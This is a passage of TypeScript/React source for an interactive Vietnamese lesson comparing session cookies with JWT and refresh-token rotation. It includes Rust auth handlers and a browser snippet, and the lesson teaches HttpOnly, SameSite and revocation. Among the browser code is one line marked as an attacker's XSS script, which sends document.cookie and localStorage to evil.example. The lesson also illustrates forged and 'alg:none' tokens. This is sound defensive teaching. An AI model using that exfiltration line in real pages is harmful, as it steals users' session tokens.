async fn refresh(State(app): State<App>, jar: CookieJar) -> ApiResult<(CookieJar, Json<Value>)> {
    let rt = jar.get("rt").map(|c| c.value()).unwrap_or_default();
    let old = app.refresh.find(&sha256(rt)).await?;                // JOIN users lấy role «find»
    let Some(old) = old.filter(|t| t.revoked_at.is_none()) else { return Err(ApiError::unauthorized("invalid_refresh")) }; «revoked»
    if old.used_at.is_some() {                                    // token ĐÃ DÙNG mà còn bị gửi lại «reuse»
        app.refresh.revoke_family(old.family_id).await?;          // → bị đánh cắp: huỷ cả họ «reuse»
        return Err(ApiError::unauthorized("refresh_reuse_detected")); «reuse»
    }
    app.refresh.mark_used(old.id).await?; «used»
    let next = app.refresh.issue(old.user_id, old.family_id).await?; // xoay vòng: token MỚI «rotate»
    let access = sign_access(&app, old.user_id, &old.role)?; «newaccess»
    Ok((jar.add(rt_cookie(next)), Json(json!({ "access_token": access, "expires_in": 900 })))) «newaccess»
}

async fn logout(State(app): State<App>, jar: CookieJar, Extension(c): Extension<Claims>) -> ApiResult<(CookieJar, StatusCode)> {
    let rt = jar.get("rt").map(|c| c.value().to_owned()).unwrap_or_default();
    app.refresh.revoke_family_of(&sha256(&rt)).await?;            // refresh token chết ngay «logoutrt»
    let _: () = app.redis.clone().set_ex(format!("deny:{}", c.jti), 1, (c.exp - now()) as u64).await?; // chặn tới lúc hết hạn «deny»
    Ok((jar.remove(Cookie::build("rt").path("/auth")), StatusCode::NO_CONTENT))
}
`,
  },
};

const BROWSER_JS = `// browser.js: code frontend chạy trong trình duyệt
const res = await fetch("/login", { method: "POST", credentials: "include",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({ email: "an@shop.vn", password: "••••••••" }) });
const data = await res.json();

// SESSION: trình duyệt tự gửi cookie sid; JS không đọc được nó (HttpOnly)
await fetch("/me", { credentials: "include" });

// JWT: frontend tự giữ access token và tự gắn header
let accessToken = data.access_token;                  // cách A: chỉ trong bộ nhớ
localStorage.setItem("token", data.access_token);     // cách B: tiện, XSS đọc được
await fetch("/me", { headers: { Authorization: \`Bearer \${accessToken}\` } });

// 401 vì hết hạn → xin access token mới. Cách A: cookie rt tự đi kèm (path=/auth)
await fetch("/auth/refresh", { method: "POST", credentials: "include" });
// Cách B: tự lấy refresh token ra gửi
await fetch("/auth/refresh", { method: "POST", body: localStorage.getItem("refresh") });

// Script XSS kẻ tấn công cài vào một bài review
new Image().src = "https://evil.example/c?" + document.cookie + JSON.stringify(localStorage);
`;

const SRC: Record<string, string> = { 'browser.js': BROWSER_JS };
function at(file: string, ...needles: string[]): string {
  const lines = SRC[file].split('\n');
  const nums = needles.map((n) => {
    const i = lines.findIndex((l) => l.includes(n));
    if (i < 0) throw new Error(`không thấy "${n}" trong ${file}`);
    return i + 1;
  });
  return `${file}:${nums.join(',')}`;
}
function span(file: string, a: string, b: string): string {
  const lines = SRC[file].split('\n');
  const i = lines.findIndex((l) => l.includes(a));
  const j = lines.findIndex((l, k) => k >= i && l.includes(b));
  if (i < 0 || j < 0) throw new Error(`không thấy "${a}".."${b}" trong ${file}`);
  return `${file}:${i + 1}-${j + 1}`;
}

/* ---------------- Thẻ giải mã ---------------- */

type Tok = 'T1' | 'T2' | 'FORGED' | 'NONE';
function jwtCard(tok: Tok, verify: string, vTone: Tone, title?: string): S['mid'] {
  const parts: Record<Tok, [string, string, string]> = {
    T1: [JWT_H, T1_P, T1_S],
    T2: [JWT_H, T2_P, T2_S],
    FORGED: [JWT_H, FORGED_P, T1_S],
    NONE: [NONE_H, NONE_P, '(trống)'],
  };
  const [h, p, sg] = parts[tok];
  const header = tok === 'NONE' ? '{"alg":"none","typ":"JWT"}' : '{"alg":"HS256","typ":"JWT"}';
  const payload: Line[] =
    tok === 'T1'
      ? [L('payload {"sub":"7","role":"user","jti":"a1f3",', 'dns'), L('         "iat":1795921200,"exp":1795922100}', 'dns'), L('         ↑ phát lúc 10:00, hết hạn 10:15')]
      : tok === 'T2'
        ? [L('payload {"sub":"7","role":"user","jti":"b7c2",', 'dns'), L('         "iat":1795922160,"exp":1795923060}', 'dns'), L('         ↑ phát lúc 10:16, hết hạn 10:31')]
        : tok === 'FORGED'
          ? [L('payload {"sub":"7","role":"admin",…}  ← sửa!', 'danger'), L('chữ ký cũ: tính cho role "user"'), L(`chữ ký đúng phải là ${ADMIN_SIG.slice(0, 12)}…`)]
          : [L('payload {"sub":"7","role":"admin"}', 'danger'), L('không có chữ ký: "alg":"none"')];
  return {
    title: title ?? 'JWT = header.payload.signature (base64url)',
    tone: 'dns',
    lines: [L(cut(h), 'kernel'), L('.' + cut(p, 43), 'dns'), L('.' + cut(sg, 43), 'net'), L(`header  ${header}`, 'kernel'), ...payload, L(verify, vTone)],
  };
}
const L = (t: string, tone?: Tone): Line => ({ t, tone });

function sessCard(note: string, tone: Tone = 'ok'): S['mid'] {
  return {
    title: 'Session id chỉ là chìa khoá để tra cứu',
    tone: 'hw',
    lines: [
      L('cookie sid (43 ký tự):'),
      L(SID, 'kernel'),
      L('= 256 bit ngẫu nhiên, không chứa dữ liệu gì'),
      L(''),
      L(`Redis  sess:${SID.slice(0, 8)}… →`, 'hw'),
      L('       {"userId":7,"role":"user"}', 'hw'),
      L(note, tone),
    ],
  };
}

/* ---------------- Kịch bản ---------------- */

function build(inputs: Record<string, unknown>) {
  const mech: Mech = inputs.mech === 'jwt' ? 'jwt' : 'session';
  const sc: Scenario = inputs.scenario === 'logout' ? 'logout' : inputs.scenario === 'xss' ? 'xss' : 'normal';
  const storage: Storage = inputs.storage === 'local' ? 'local' : 'memory';
  const J = mech === 'jwt';
  const LOCAL = J && storage === 'local';
  const F = J ? 'jwt' : 'session';

  const r = recorder<S>({ msgs: [], jar: [], mid: null, store: [], checks: [], clock: '10:00', verdict: null, xOn: false });
  const s = r.state;
  let mid = 0;
  const send = (from: Lane, to: Lane, text: string, tone: Tone) => {
    s.msgs.push({ id: `m${mid++}`, from, to, text, tone });
    if (from === 'X' || to === 'X') s.xOn = true;
  };
  const sessRow = (t = '1800 s'): StoreRow => ({ k: `sess:${SID.slice(0, 8)}…`, v: '{"userId":7}', t, tone: 'hw' });

  /* ---------- 1. Mở đầu ---------- */
  r.step({
    title: 'HTTP không nhớ bạn là ai',
    note: (
      <>
        <p>
          Mỗi request HTTP độc lập với request trước. Sau khi bạn nhập đúng mật khẩu một lần, server cần cách nào đó để nhận ra{' '}
          <b>mọi request sau</b> là của bạn, mà không bắt bạn gửi lại mật khẩu mỗi lần.
        </p>
        <p>
          Có hai trường phái. <b>Session</b>: server nhớ (lưu phiên ở Redis/DB), client chỉ cầm một "số thẻ" ngẫu nhiên.{' '}
          <b>Token tự chứa (JWT)</b>: server không nhớ gì, client cầm một tờ giấy có ghi "đây là user 7" kèm chữ ký mà chỉ server tạo được.
          Bài này đang chạy cơ chế <b>{J ? 'JWT' : 'session'}</b>.
        </p>
      </>
    ),
    code: span('browser.js', 'const res = await fetch("/login"', 'const data = await res.json()'),
    log: log.app(`cơ chế: ${J ? 'JWT + refresh token' : 'session cookie + Redis'}, kịch bản: ${sc}`),
  });

  /* ---------- 2. Login ---------- */
  r.step(
    {
      title: 'POST /login: email + mật khẩu',
      note: (
        <p>
          Form đăng nhập gửi email và mật khẩu trong body, <b>chỉ qua HTTPS</b> (bài <a href="#/lesson/tls-handshake">TLS</a>). Mật khẩu
          không bao giờ được nằm trên URL (query string bị ghi vào log, lịch sử trình duyệt). Endpoint này nên có rate limit riêng để chống
          dò mật khẩu.
        </p>
      ),
      code: `${F}:@loginroute`,
      log: log.net('→ POST /login {email, password}'),
    },
    () => send('B', 'A', 'POST /login', 'app'),
  );

  r.step(
    {
      title: 'So mật khẩu với hash bcrypt',
      note: (
        <>
          <p>
            Database chỉ lưu <b>hash</b> của mật khẩu, kiểu <code>$2b$12$…</code> (bcrypt/argon2, có salt riêng từng user). Server hash
            mật khẩu vừa nhận rồi so. bcrypt cố ý <b>chậm</b> (~100 ms) để nếu DB bị lộ, kẻ tấn công không thử được hàng tỉ mật khẩu mỗi giây.
          </p>
          <p>Sai email hay sai mật khẩu đều trả cùng một lỗi, để không ai dùng form login dò xem email nào đã đăng ký.</p>
        </>
      ),
      code: J ? 'jwt:@verifypw' : 'session:@login',
      log: [log.app('SELECT hash FROM users WHERE email=…'), log.ok('bcrypt.compare → true (user 7)')],
    },
    () => {
      send('A', 'D', 'lấy hash user', 'hw');
      send('D', 'A', '$2b$12$Qx…', 'hw');
    },
  );

  /* ---------- 4. Tạo phiên / ký token ---------- */
  if (!J) {
    r.step(
      {
        title: 'Tạo session id ngẫu nhiên, lưu phiên vào Redis',
        note: (
          <>
            <p>
              Server sinh <b>32 byte ngẫu nhiên</b> từ nguồn ngẫu nhiên an toàn (CSPRNG: <code>crypto/rand</code>, <code>SecureRandom</code>, <code>RandomNumberGenerator</code>…), không đoán được. Dữ liệu phiên (user
              7, quyền...) nằm ở <b>Redis</b> dưới khoá <code>sess:&lt;sid&gt;</code>, tự hết hạn sau 1800 giây.
            </p>
            <p>
              Luôn tạo id <b>mới</b> ngay sau khi đăng nhập, không dùng lại id có từ trước (chống <i>session fixation</i>: kẻ tấn công cài sẵn
              một sid cho nạn nhân rồi chờ nạn nhân đăng nhập).
            </p>
          </>
        ),
        code: 'session:@sid,@store,@index',
        log: log.app(`SET sess:${SID.slice(0, 8)}… EX 1800`),
      },
      () => {
        send('A', 'D', `SET sess:${SID_S} EX 1800`, 'hw');
        s.store = [sessRow(), { k: 'user:7:sessions', v: `{${SID.slice(0, 8)}…}`, t: '' }];
        s.mid = sessCard('TTL 1800 s');
      },
    );
  } else {
    r.step(
      {
        title: 'Ký JWT: header.payload.signature',
        note: (
          <>
            <p>
              Server ghép <b>header</b> (thuật toán HS256) và <b>payload</b> (claims: <code>sub</code> = user 7, <code>role</code>,{' '}
              <code>jti</code> = id của token, <code>exp</code> = hết hạn lúc 10:15), mã hoá base64url từng phần, rồi tính{' '}
              <b>chữ ký</b> = HMAC-SHA256(header.payload, SECRET). Không ghi gì vào database cho access token.
            </p>
            <p>
              Đồng thời server tạo một <b>refresh token</b> ngẫu nhiên sống lâu (vd 14 ngày), lưu <b>hash</b> của nó vào DB, thuộc "họ" F1.
              Access token ngắn hạn để dùng, refresh token dài hạn chỉ để xin access token mới.
            </p>
          </>
        ),
        code: 'jwt:@sign,@issue',
        log: [log.app('sign JWT (HS256, exp=15m, jti=a1f3)'), log.app('INSERT refresh_tokens (rt1, family F1)')],
      },
      () => {
        send('A', 'D', 'lưu hash rt1 (họ F1)', 'hw');
        s.store = [{ k: 'rt1 · 9f2c…', v: 'F1', t: 'active', tone: 'ok' }];
        s.mid = jwtCard('T1', 'HMAC-SHA256(header.payload, SECRET) = sig', 'net');
      },
    );
  }

  /* ---------- 5. Response ---------- */
  if (!J) {
    r.step(
      {
        title: 'Set-Cookie: sid=…; HttpOnly; Secure; SameSite=Lax',
        note: (
          <>
            <p>Server trả cookie chứa sid. Ba cờ quan trọng:</p>
            <ul>
              <li>
                <b>HttpOnly</b>: JavaScript trong trang <b>không đọc được</b> cookie này (<code>document.cookie</code> không thấy). XSS không
                đánh cắp được.
              </li>
              <li>
                <b>Secure</b>: chỉ gửi qua HTTPS.
              </li>
              <li>
                <b>SameSite=Lax</b>: request do trang <b>khác</b> khởi tạo (form POST từ evil.example) sẽ không kèm cookie.
              </li>
            </ul>
          </>
        ),
        code: 'session:@cookie',
        log: log.net('← 200 Set-Cookie: sid=…; HttpOnly; Secure; SameSite=Lax'),
      },
      () => {
        send('A', 'B', '200 + Set-Cookie sid', 'ok');
        s.jar = [{ where: 'cookie', name: 'sid', value: SID_S, js: false }];
      },
    );
  } else {
    r.step(
      {
        title: LOCAL ? 'Trả access + refresh token trong body' : 'Access token trong body, refresh token trong cookie HttpOnly',
        note: LOCAL ? (
          <>
            <p>
              Frontend nhận cả <code>access_token</code> và <code>refresh_token</code> trong JSON rồi cất vào <b>localStorage</b>: tiện, F5
              không mất, mọi tab đều dùng được.
            </p>
            <p>
              Cái giá: <b>mọi</b> đoạn JavaScript chạy trên trang đều đọc được localStorage, kể cả script quảng cáo, thư viện bên thứ ba bị
              nhiễm mã độc, hay một lỗ XSS. Hãy để ý cột "JS đọc?" ở bảng bên phải.
            </p>
          </>
        ) : (
          <>
            <p>
              <code>access_token</code> đi trong body, frontend giữ trong <b>một biến JS</b> (bộ nhớ), mất khi F5 thì gọi refresh lấy lại.
              Refresh token đi trong cookie <b>HttpOnly; Secure; SameSite=Strict; Path=/auth</b>: JS không đọc được, và trình duyệt chỉ gửi
              nó tới đúng các URL <code>/auth/*</code>.
            </p>
            <p>Đây là cách phối hợp được khuyên dùng cho SPA: token dài hạn không bao giờ lộ ra cho JavaScript.</p>
          </>
        ),
        code: LOCAL ? 'jwt:@local' : 'jwt:@rtcookie,@resp',
        log: log.net(LOCAL ? '← 200 {access_token, refresh_token}' : '← 200 {access_token} + Set-Cookie: rt=…; HttpOnly'),
      },
      () => {
        send('A', 'B', LOCAL ? '200 {access, refresh}' : '200 {access} + cookie rt', 'ok');
        s.jar = LOCAL
          ? [
              { where: 'localStorage', name: 'token', value: 'eyJhbGci…', js: true },
              { where: 'localStorage', name: 'refresh', value: 'rt1 9f2c…', js: true },
            ]
          : [
              { where: 'bộ nhớ JS', name: 'accessToken', value: 'eyJhbGci…', js: true },
              { where: 'cookie /auth', name: 'rt', value: 'rt1 9f2c…', js: false },
            ];
      },
    );
  }

  /* ---------- 6. SameSite / payload đọc được ---------- */
  if (!J) {
    r.step(
      {
        title: 'SameSite chặn CSRF',
        note: (
          <>
            <p>
              Bạn đang đăng nhập shop.vn thì mở một trang lạ. Trang đó có form ẩn tự submit <code>POST https://api.shop.vn/transfer</code>.
              Ngày xưa trình duyệt <b>tự kèm cookie</b> của shop.vn vào request này và server tưởng chính bạn bấm nút: đó là{' '}
              <b>CSRF</b>.
            </p>
            <p>
              Với <code>SameSite=Lax</code>, request POST khởi tạo từ site khác <b>không kèm cookie</b>, nên server trả 401. Lax vẫn kèm cookie
              khi bạn bấm link sang shop.vn (GET điều hướng), vì vậy GET tuyệt đối không được đổi dữ liệu. Ứng dụng nhạy cảm thêm CSRF token
              cho chắc.
            </p>
          </>
        ),
        code: 'session:@cookie',
        log: [log.warn('evil.example: form POST → api.shop.vn/transfer'), log.ok('SameSite=Lax: không kèm cookie → 401')],
      },
      () => {
        send('X', 'B', 'trang lạ: form ẩn tự submit', 'danger');
        send('B', 'A', 'POST /transfer (không cookie)', 'danger');
        send('A', 'B', '401', 'danger');
        s.checks = [
          { t: 'request từ site khác', ok: false },
          { t: 'cookie bị giữ lại', ok: true },
        ];
        s.verdict = { text: 'CSRF thất bại', tone: 'ok' };
      },
    );
  } else {
    r.step(
      {
        title: 'Payload chỉ là base64: ai cũng đọc được',
        note: (
          <>
            <p>
              JWT <b>không mã hoá</b>, chỉ <b>ký</b>. Ai cầm token cũng giải được payload bằng <code>atob()</code> hay jwt.io: thấy user id,
              role, thời hạn. Chữ ký chỉ đảm bảo <b>không ai sửa được</b> mà không bị phát hiện.
            </p>
            <p>
              Vì vậy đừng nhét email, số điện thoại, quyền chi tiết hay bất cứ gì nhạy cảm vào payload. Token cũng đi kèm <b>mọi</b> request:
              payload càng to, mỗi request càng nặng.
            </p>
          </>
        ),
        code: 'jwt:@sign',
        log: log.app('atob(payload) → {"sub":"7","role":"user",…}'),
      },
      () => {
        s.mid = jwtCard('T1', 'base64url ≠ mã hoá: ai cũng giải được payload', 'kernel');
      },
    );
  }

  /* ---------- 7-9. Request có xác thực ---------- */
  r.step(
    {
      title: J ? 'GET /me + Authorization: Bearer …' : 'GET /me: cookie tự đi kèm',
      note: J ? (
        <p>
          Frontend tự gắn header <code>Authorization: Bearer &lt;token&gt;</code> vào mỗi request API. Trình duyệt không tự làm việc này,
          nên CSRF không áp dụng được với header (trang lạ không biết token). Đổi lại, token phải nằm ở nơi JavaScript đọc được.
        </p>
      ) : (
        <p>
          Frontend không phải làm gì: trình duyệt tự thêm <code>Cookie: sid=…</code> vào mọi request tới api.shop.vn (cùng site). Code JS
          thậm chí không biết giá trị sid.
        </p>
      ),
      code: J ? at('browser.js', 'Authorization: `Bearer') : at('browser.js', 'await fetch("/me", { credentials: "include" })'),
      log: log.net(J ? '→ GET /me (Authorization: Bearer eyJ…)' : `→ GET /me (Cookie: sid=${SID_S})`),
    },
    () => {
      send('B', 'A', J ? 'GET /me + Bearer eyJ…' : 'GET /me + cookie sid', 'app');
      s.checks = [];
      s.verdict = null;
    },
  );

  r.step(
    {
      title: J ? 'Kiểm chữ ký và exp: không cần hỏi ai' : 'Tra Redis: sid này là ai?',
      note: J ? (
        <>
          <p>
            Server tách token làm 3 phần, tự tính lại HMAC-SHA256 của <code>header.payload</code> bằng SECRET và so với chữ ký. Khớp, nghĩa là
            payload do chính server tạo và chưa bị sửa. Rồi kiểm <code>exp</code>: 10:01 &lt; 10:15, còn hạn.
          </p>
          <p>
            Toàn bộ chỉ tốn vài micro giây CPU, <b>không chạm database</b>. Đây là điểm mạnh của JWT: service nào có key là tự xác minh được.
            Với RS256/ES256, các service khác chỉ cần <b>public key</b> để kiểm, không ai ngoài auth server ký được.
          </p>
        </>
      ) : (
        <>
          <p>
            Server lấy sid trong cookie, gọi <code>GET sess:{SID.slice(0, 8)}…</code> trên Redis. Có dữ liệu: đây là user 7. Rồi đặt lại TTL
            1800 giây (sliding expiry: còn dùng thì còn sống).
          </p>
          <p>
            Mỗi request tốn một lần hỏi Redis (~0.2–1 ms trong cùng datacenter). Đó là cái giá của session, và cũng là sức mạnh của nó: server
            luôn có <b>tiếng nói cuối cùng</b>, xoá key là phiên chết ngay.
          </p>
        </>
      ),
      code: J ? 'jwt:@verify' : 'session:@get,@miss,@slide,@user',
      log: J ? log.ok('verify JWT: chữ ký ✓, exp 10:15 > 10:01 ✓') : [log.app(`GET sess:${SID_S} → {"userId":7}`), log.app(`EXPIRE sess:${SID_S} 1800`)],
    },
    () => {
      s.clock = '10:01';
      if (J) {
        s.checks = [
          { t: 'alg = HS256', ok: true },
          { t: 'chữ ký khớp', ok: true },
          { t: 'exp 10:15 > 10:01', ok: true },
        ];
        s.mid = jwtCard('T1', 'HMAC tính lại == chữ ký ✓  ·  exp còn hạn ✓', 'ok');
      } else {
        send('A', 'D', `GET sess:${SID_S}`, 'hw');
        send('D', 'A', '{"userId":7}', 'hw');
        s.checks = [
          { t: 'có cookie sid', ok: true },
          { t: 'Redis có key', ok: true },
          { t: 'gia hạn TTL', ok: true },
        ];
        s.mid = sessCard('tìm thấy → user 7, TTL đặt lại 1800 s');
      }
    },
  );

  r.step(
    {
      title: '200 {"id": 7}',
      note: (
        <p>
          Handler nhận thông tin user đã được middleware điền sẵn (vào request context) và trả dữ liệu. Code nghiệp vụ không cần biết xác thực bằng cách nào.
          Phần xác thực (bạn là ai) xong; phần phân quyền (bạn được làm gì, vd chỉ xem đơn của mình) vẫn phải kiểm tra trong từng handler (bài{' '}
          <a href="#/lesson/rest-api-design">Thiết kế REST API</a>, mã 403).
        </p>
      ),
      code: `${F}:@me`,
      log: log.ok('← 200 {"id":7}'),
    },
    () => {
      send('A', 'B', '200 {"id":7}', 'ok');
      s.verdict = { text: 'đã xác thực: user 7', tone: 'ok' };
    },
  );

  /* ================= Nhánh kịch bản ================= */
  if (sc === 'normal' && !J) {
    r.step(
      {
        title: 'Nhiều server API dùng chung một Redis',
        note: (
          <p>
            Request tiếp theo được load balancer đưa tới server API #2. Server này chưa từng thấy bạn, nhưng nó hỏi cùng Redis nên vẫn nhận ra
            user 7. Nhờ để phiên ở kho dùng chung, các server API là <b>stateless</b>, thêm bớt máy thoải mái, không cần sticky session (bài{' '}
            <a href="#/lesson/stateless-scaling">Stateless & scale ngang</a>). Đổi lại, Redis thành phụ thuộc quan trọng: Redis chết là cả hệ
            thống không ai đăng nhập được.
          </p>
        ),
        code: 'session:@get',
        log: [log.net('→ GET /orders (server API #2)'), log.app(`API #2: GET sess:${SID_S} → user 7`)],
      },
      () => {
        s.clock = '10:05';
        send('B', 'A', 'GET /orders (API #2)', 'app');
        send('A', 'D', `GET sess:${SID_S}`, 'hw');
        send('D', 'A', '{"userId":7}', 'hw');
        send('A', 'B', '200 [...]', 'ok');
      },
    );
    r.step(
      {
        title: 'Sliding expiry: còn hoạt động thì còn đăng nhập',
        note: (
          <p>
            10:20 user bấm tiếp. Mỗi request gọi <code>EXPIRE</code> đặt lại TTL 1800 s, nên phiên hết hạn <b>30 phút sau lần hoạt động cuối</b>,
            không phải 30 phút sau khi đăng nhập. Nên có thêm hạn <b>tuyệt đối</b> (vd 7 ngày, lưu trong value) để một phiên bị đánh cắp không
            sống mãi.
          </p>
        ),
        code: 'session:@slide',
        log: log.app(`10:20 EXPIRE sess:${SID_S} 1800 → hết hạn 10:50`),
      },
      () => {
        s.clock = '10:20';
        send('A', 'D', 'EXPIRE … 1800', 'hw');
        s.store[0] = sessRow('1800 s (→10:50)');
        s.mid = sessCard('hoạt động lúc 10:20 → sống tới 10:50');
      },
    );
    r.step(
      {
        title: 'Bỏ máy 35 phút: Redis tự xoá phiên',
        note: (
          <p>
            Không có request nào từ 10:20. Đến 10:50 TTL về 0 và Redis tự xoá key <code>sess:{SID.slice(0, 8)}…</code>. Server không cần cron
            dọn dẹp. Cookie trong trình duyệt có thể vẫn còn, nhưng giờ nó chỉ là một chìa khoá không mở được cửa nào.
          </p>
        ),
        log: log.warn('10:50 Redis: key sess:… hết TTL → bị xoá'),
      },
      () => {
        s.clock = '10:55';
        s.store = s.store.filter((x) => !x.k.startsWith('sess:'));
        s.mid = sessCard('Redis: (nil), key đã hết hạn', 'danger');
        s.checks = [];
        s.verdict = null;
      },
    );
    r.step(
      {
        title: 'GET /me → Redis (nil) → 401',
        note: (
          <p>
            User quay lại, bấm "Đơn của tôi". Cookie sid vẫn được gửi, nhưng Redis trả <code>nil</code>, server trả <b>401</b>. Frontend thấy
            401 thì chuyển về trang đăng nhập (hoặc hiện hộp đăng nhập lại mà vẫn giữ nguyên trang đang xem).
          </p>
        ),
        code: 'session:@miss',
        log: [log.app(`GET sess:${SID_S} → (nil)`), log.warn('← 401 session_expired')],
      },
      () => {
        send('B', 'A', 'GET /me + cookie sid', 'app');
        send('A', 'D', `GET sess:${SID_S}`, 'hw');
        send('D', 'A', '(nil)', 'danger');
        send('A', 'B', '401 session_expired', 'danger');
        s.checks = [
          { t: 'có cookie sid', ok: true },
          { t: 'Redis có key', ok: false },
        ];
        s.verdict = { text: 'phiên đã hết hạn', tone: 'danger' };
      },
    );
    r.step(
      {
        title: 'Đăng nhập lại: luôn cấp session id MỚI',
        note: (
          <p>
            User đăng nhập lại, server sinh sid hoàn toàn mới, ghi đè cookie cũ. Quy tắc: mỗi khi mức quyền thay đổi (đăng nhập, nâng quyền
            admin, đổi mật khẩu) thì đổi sid. Id cũ, nếu đã lọt ra đâu đó, trở nên vô dụng.
          </p>
        ),
        code: 'session:@sid,@store,@index,@cookie',
        log: [log.net('→ POST /login'), log.ok('← 200 Set-Cookie: sid=<mới>')],
      },
      () => {
        s.clock = '10:56';
        send('B', 'A', 'POST /login', 'app');
        send('A', 'D', 'SET sess:Zq81… EX 1800', 'hw');
        send('A', 'B', '200 + cookie sid mới', 'ok');
        s.store = [{ k: 'sess:Zq81Lw0p…', v: '{"userId":7}', t: '1800 s', tone: 'hw' }, ...s.store];
        s.jar = [{ where: 'cookie', name: 'sid', value: 'Zq81…', js: false }];
        s.checks = [];
        s.verdict = { text: 'phiên mới', tone: 'ok' };
      },
    );
  }

  if (sc === 'normal' && J) {
    r.step(
      {
        title: '10:16: access token hết hạn → 401',
        note: (
          <p>
            Token phát lúc 10:00 có <code>exp</code> 10:15. Request lúc 10:16: chữ ký vẫn đúng nhưng thư viện JWT báo lỗi{' '}
            <b>token hết hạn</b>, server trả <b>401</b> <code>token_expired</code>. Hạn ngắn là <b>cố ý</b>: server không thu hồi được JWT, nên hạn ngắn giới
            hạn thiệt hại nếu token bị lộ.
          </p>
        ),
        code: 'jwt:@catch',
        log: [log.net('→ GET /me (token cũ)'), log.warn('← 401 token_expired')],
      },
      () => {
        s.clock = '10:16';
        send('B', 'A', 'GET /me + Bearer (T1)', 'app');
        send('A', 'B', '401 TokenExpired', 'danger');
        s.checks = [
          { t: 'chữ ký khớp', ok: true },
          { t: 'exp 10:15 > 10:16', ok: false },
        ];
        s.mid = jwtCard('T1', 'chữ ký ✓  ·  exp 10:15 < bây giờ 10:16 ✗', 'danger');
        s.verdict = { text: 'access token hết hạn', tone: 'danger' };
      },
    );
    r.step(
      {
        title: 'POST /auth/refresh với refresh token rt1',
        note: (
          <p>
            Frontend bắt được 401 và tự gọi <code>/auth/refresh</code>, người dùng không thấy gì.{' '}
            {LOCAL ? (
              <>Ở cách B, JS lấy refresh token từ localStorage rồi gửi trong body.</>
            ) : (
              <>
                Cookie <code>rt</code> có <code>Path=/auth</code> nên trình duyệt tự kèm vào request này (và chỉ request này). JS không chạm
                được vào nó.
              </>
            )}
          </p>
        ),
        code: LOCAL ? at('browser.js', 'body: localStorage.getItem("refresh")') : at('browser.js', 'await fetch("/auth/refresh", { method: "POST", credentials: "include" })'),
        log: log.net('→ POST /auth/refresh (rt1)'),
      },
      () => {
        send('B', 'A', 'POST /auth/refresh (rt1)', 'app');
        s.checks = [];
      },
    );
    r.step(
      {
        title: 'Xoay vòng: rt1 thành "đã dùng", cấp rt2',
        note: (
          <>
            <p>
              Server tìm hash của rt1 trong DB: còn hiệu lực, chưa dùng. Nó đánh dấu rt1 <b>đã dùng</b> và cấp <b>rt2</b> cùng họ F1. Mỗi refresh
              token chỉ dùng được <b>một lần</b>: đó là <b>refresh token rotation</b>.
            </p>
            <p>
              Lợi ích: nếu rt1 bị đánh cắp và có hai bên cùng dùng, bên đến sau sẽ trình một token "đã dùng", server biết ngay có chuyện và huỷ cả
              họ (thử kịch bản XSS + localStorage để xem).
            </p>
          </>
        ),
        code: 'jwt:@find,@revoked,@reuse,@used,@rotate',
        log: [log.app('rt1: active → used'), log.app('INSERT rt2 (family F1)')],
      },
      () => {
        send('A', 'D', 'rt1 → used; lưu rt2', 'hw');
        s.store = [
          { k: 'rt1 · 9f2c…', v: 'F1', t: 'used', tone: 'muted' },
          { k: 'rt2 · 41ab…', v: 'F1', t: 'active', tone: 'ok' },
        ];
      },
    );
    r.step(
      {
        title: 'Access token mới (hết hạn 10:31) + rt2',
        note: (
          <p>
            Response mang access token mới (<code>jti b7c2</code>, exp 10:31) và rt2. Frontend thay token cũ bằng token mới. Người dùng hoạt
            động liên tục thì cứ 15 phút lặp lại một lần refresh; nghỉ quá 14 ngày (hạn của refresh token) thì phải đăng nhập lại.
          </p>
        ),
        code: 'jwt:@newaccess',
        log: log.ok('← 200 {access_token: T2} + rt2'),
      },
      () => {
        send('A', 'B', '200 {access T2} + rt2', 'ok');
        s.mid = jwtCard('T2', 'token mới, chữ ký mới', 'ok');
        s.jar = s.jar.map((j) => (j.name === 'rt' || j.name === 'refresh' ? { ...j, value: 'rt2 41ab…' } : { ...j, value: 'eyJ…b7c2' }));
        s.verdict = null;
      },
    );
    r.step(
      {
        title: 'Gửi lại GET /me → 200',
        note: (
          <p>
            Frontend chạy lại request vừa hỏng với token mới. Toàn bộ vòng 401 → refresh → retry xảy ra trong một interceptor (axios, wrapper
            của fetch). Nhớ chỉ cho <b>một</b> request refresh chạy tại một thời điểm, các request khác chờ nó: nếu 5 request cùng refresh bằng
            rt1, 4 cái sau sẽ bị coi là "dùng lại" và kích hoạt thu hồi.
          </p>
        ),
        code: 'jwt:@verify',
        log: [log.net('→ GET /me + Bearer T2'), log.ok('← 200 {"id":7}')],
      },
      () => {
        send('B', 'A', 'GET /me + Bearer (T2)', 'app');
        send('A', 'B', '200 {"id":7}', 'ok');
        s.checks = [
          { t: 'chữ ký khớp', ok: true },
          { t: 'exp 10:31 > 10:16', ok: true },
        ];
        s.verdict = { text: 'đã xác thực: user 7', tone: 'ok' };
      },
    );
  }

  if (sc === 'logout' && !J) {
    r.step(
      {
        title: 'POST /logout: DEL key trong Redis',
        note: (
          <p>
            User bấm Đăng xuất. Server xoá <code>sess:{SID.slice(0, 8)}…</code> khỏi Redis. Từ micro giây này, sid đó <b>vô giá trị</b> với mọi
            server API, dù ai đang giữ nó.
          </p>
        ),
        code: 'session:@del',
        log: [log.net('→ POST /logout'), log.app(`DEL sess:${SID_S}`)],
      },
      () => {
        s.clock = '10:05';
        send('B', 'A', 'POST /logout + cookie', 'app');
        send('A', 'D', `DEL sess:${SID_S}`, 'hw');
        s.store = s.store.filter((x) => !x.k.startsWith('sess:'));
        s.mid = sessCard('Redis: (nil), đã xoá khi logout', 'danger');
        s.checks = [];
        s.verdict = null;
      },
    );
    r.step(
      {
        title: '204 + xoá cookie ở trình duyệt',
        note: (
          <p>
            Response kèm <code>Set-Cookie: sid=; Max-Age=0</code> để trình duyệt bỏ cookie. Nhưng an toàn không dựa vào bước này: kể cả trình
            duyệt không xoá, cookie đã vô dụng vì phía server đã quên phiên.
          </p>
        ),
        code: 'session:@clear',
        log: log.ok('← 204 Set-Cookie: sid=; Max-Age=0'),
      },
      () => {
        send('A', 'B', '204 + xoá cookie', 'ok');
        s.jar = [];
      },
    );
    r.step(
      {
        title: 'Ai đó còn giữ bản sao cookie cũ → 401 ngay',
        note: (
          <p>
            Giả sử trước đó cookie bị chép (máy dùng chung, extension độc, log của proxy). Kẻ giữ bản sao gửi request lúc 10:06: Redis trả{' '}
            <code>nil</code>, server trả <b>401</b>. Thu hồi với session là <b>tức thì và tuyệt đối</b>.
          </p>
        ),
        code: 'session:@miss',
